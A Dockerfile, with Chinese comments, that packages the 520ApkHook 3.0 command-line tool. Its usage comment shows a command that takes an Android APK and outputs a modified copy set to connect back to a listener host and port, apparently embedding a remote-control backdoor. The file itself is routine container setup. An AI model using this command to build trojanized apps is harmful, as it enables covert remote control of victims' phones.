# 520ApkHook 3.0 —— 纯命令行镜像
#
#   docker build -t 520apkhook:3.0 .
#   docker run --rm -v "$PWD/apks:/data" -v "$PWD/out:/out" 520apkhook:3.0 \
#          -n /data/app.apk -m 6 --lhost 192.0.2.10 --lport 4444 -o /out/app.520.apk
#
# 镜像里带好 JRE 与全部 libs/，无需在宿主机装 Java。

FROM python:3.12-slim

ENV DEBIAN_FRONTEND=noninteractive \
    PYTHONIOENCODING=utf-8 \
    PYTHONUNBUFFERED=1 \
    LANG=C.UTF-8

RUN apt-get update \
 && apt-get install -y --no-install-recommends \
        openjdk-17-jre-headless \
        unzip zip ca-certificates \
 && rm -rf /var/lib/apt/lists/*

WORKDIR /app
COPY requirements.txt ./
RUN pip install --no-cache-dir -r requirements.txt

COPY . .

# WorkDir 落在卷上，方便把产物带走
VOLUME ["/out"]
ENTRYPOINT ["python", "main.py"]
CMD ["--help"]
